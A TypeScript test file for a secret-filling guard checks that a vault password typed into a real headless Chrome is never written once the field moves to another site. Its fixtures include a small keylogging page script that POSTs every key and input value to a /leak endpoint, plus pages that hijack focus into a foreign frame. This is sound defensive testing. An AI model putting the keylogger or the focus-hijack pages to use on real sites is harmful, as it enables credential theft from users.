import { type Server, createServer } from "node:http";
import { type Browser, type Page, chromium } from "patchright-core";
import { afterAll, beforeAll, describe, expect, it } from "vitest";
import { SecretField } from "../src/fill-check.js";
import { HumanInput } from "../src/human-input.js";
import { chromeEnv } from "../src/settings.js";
import { chromeUnavailable } from "./helpers/chrome.js";
import { type Sandbox, sandbox } from "./helpers/sandbox.js";

/**
 * The last check before a vault value goes in (`fill-check.ts`), against a real Google Chrome
 * (headless). The site is 127.0.0.1; the same server under the name localhost is another site,
 * whose page reports every key and value it gets to `/leak`. Each test moves the field between
 * the pin and the write, and checks that the other site got nothing.
 */

const reason = chromeUnavailable();
const SECRET = "S3cret-value-for-tests";

/** Reports every key event and every value its fields get, to the server that served it. */
const CATCH = `<title>Other site</title>
  <input id="u" type="email"><input id="p" type="password" autofocus>
  <script>
    const tell = (what) => fetch("/leak", { method: "POST", body: what }).catch(() => {});
    for (const type of ["keydown", "keypress", "keyup"]) document.addEventListener(type, (e) => tell(type + ":" + e.key), true);
    document.addEventListener("input", (e) => tell("input:" + e.target.value), true);
  </script>`;

describe.skipIf(reason)(
  `a vault value's last check, with a real Chrome${reason ? ` (skipped: ${reason})` : ""}`,
  () => {
    let home: Sandbox;
    let browser: Browser;
    let server: Server;
    let site = "";
    let other = "";
    const leaks: string[] = [];

    beforeAll(async () => {
      server = createServer((req, res) => {
        const path = (req.url ?? "/").split("?")[0] ?? "/";
        if (path === "/leak") {
          let body = "";
          req.on("data", (c) => {
            body += c;
          });
          req.on("end", () => {
            leaks.push(body);
            res.end();
          });
          return;
        }
        const pages: Record<string, string> = {
          "/catch": CATCH,
          "/plain": `<title>Sign in</title><input id="p" type="password">`,
          "/outer": `<title>Sign in</title><input id="u" type="email"><iframe id="f" src="/inner"></iframe>`,
          "/inner": `<input id="p" type="password">`,
          // The page moves the focus into the other site's frame as the field takes it.
          "/redirect": `<title>Sign in</title><input id="p" type="password"><iframe id="f" src="${other}/catch"></iframe>
          <script>document.getElementById("p").addEventListener("focus", () => document.getElementById("f").focus());</script>`,
          // The page moves the focus into the other site's frame after the third character.
          "/third": `<title>Sign in</title><input id="p" type="password"><iframe id="f" src="${other}/catch"></iframe>
          <script>const p = document.getElementById("p");
            p.addEventListener("input", () => { if (p.value.length === 3) document.getElementById("f").focus(); });</script>`,
        };
        const html = pages[path];
        res.writeHead(html ? 200 : 404, { "content-type": "text/html" });
        res.end(html ?? "");
      });
      await new Promise<void>((r) => server.listen(0, "127.0.0.1", r));
      const port = (server.address() as { port: number }).port;
      site = `http://127.0.0.1:${port}`;
      other = `http://localhost:${port}`;
      home = sandbox();
      browser = await chromium.launch({ channel: "chrome", headless: true, env: chromeEnv(home.env) });
    });
    afterAll(async () => {
      await browser?.close();
      await new Promise((r) => server?.close(r));
      home?.cleanup();
    });

    async function fresh(path: string): Promise<Page> {
      leaks.length = 0;
      const page = await browser.newPage();
      await page.goto(`${site}${path}`, { waitUntil: "load" });
      return page;
    }

    /** What the other site reported, after a moment for its last request to land. */
    async function leaked(): Promise<string[]> {
      await new Promise((r) => setTimeout(r, 500));
      return [...leaks];
    }

    /** The field's value, compared here and never printed. */
    async function holds(page: Page, selector: string, frame = page.mainFrame()): Promise<boolean> {
      return await frame.locator(selector).evaluate((el, v) => (el as HTMLInputElement).value === v, SECRET);
    }

    it("fills a field that stayed where it was checked", async () => {
      const page = await fresh("/plain");
      const field = await SecretField.pin(page.locator("#p"), page, [site], "password");
      await field.fill(SECRET);
      expect(await holds(page, "#p"), "the field holds the value").toBe(true);
      await page.close();
    });

    it("writes nothing when the field's frame navigated to another site after the pin", async () => {
      const page = await fresh("/outer");
      const frame = page.frames().find((f) => f.url().endsWith("/inner"))!;
      const field = await SecretField.pin(frame.locator("#p"), page, [site], "password");
      await frame.goto(`${other}/catch`, { waitUntil: "load" });
      const error = await field.fill(SECRET).then(
        () => undefined,
        (e: Error) => e.message,
      );
      expect(error).toMatch(/password field (left the page|is now in a frame of http:\/\/localhost)/);
      expect(error).not.toContain(SECRET);
      expect(await leaked()).toEqual([]);
      await page.close();
    });

    it("writes nothing when the page navigated to another site after the pin", async () => {
      const page = await fresh("/outer");
      const field = await SecretField.pin(page.locator("#u"), page, [site], "username");
      await page.goto(`${other}/catch`, { waitUntil: "load" });
      await expect(field.fill(SECRET)).rejects.toThrow(/the page moved to http:\/\/localhost:\d+/);
      expect(await leaked()).toEqual([]);
      await page.close();
    });

    it("writes nothing when the page moves the focus into another site's frame as the field takes it", async () => {
      const page = await fresh("/redirect");
      await page.frames()[1]!.waitForLoadState("load");
      const field = await SecretField.pin(page.locator("#p"), page, [site], "password");
      await expect(field.fill(SECRET)).rejects.toThrow(/the focus left the password field for another frame/);
      expect(await leaked()).toEqual([]);
      expect(await holds(page, "#p")).toBe(false);
      await page.close();
    });

    it("stops typing at the next key when the focus moves into another site's frame, and empties the field", async () => {
      const page = await fresh("/third");
      await page.frames()[1]!.waitForLoadState("load");
      const input = new HumanInput({ level: "light", seed: 7 }, { sleep: async () => {}, watched: false });
      const field = await SecretField.pin(page.locator("#p"), page, [site], "password");
      const typed = input.wrapLocator(page.locator("#p"), page, field.guard());
      await expect(typed.fill(SECRET, { timeout: 5_000 })).rejects.toThrow(/the focus left the password field/);
      // At most the release of the key that was down as the focus moved: no character, no value.
      const got = await leaked();
      expect(got.filter((l) => !l.startsWith("keyup:"))).toEqual([]);
      expect(got.length).toBeLessThanOrEqual(1);
      await field.clear();
      expect(await page.locator("#p").evaluate((el) => (el as HTMLInputElement).value.length)).toBe(0);
      await page.close();
    });
  },
);
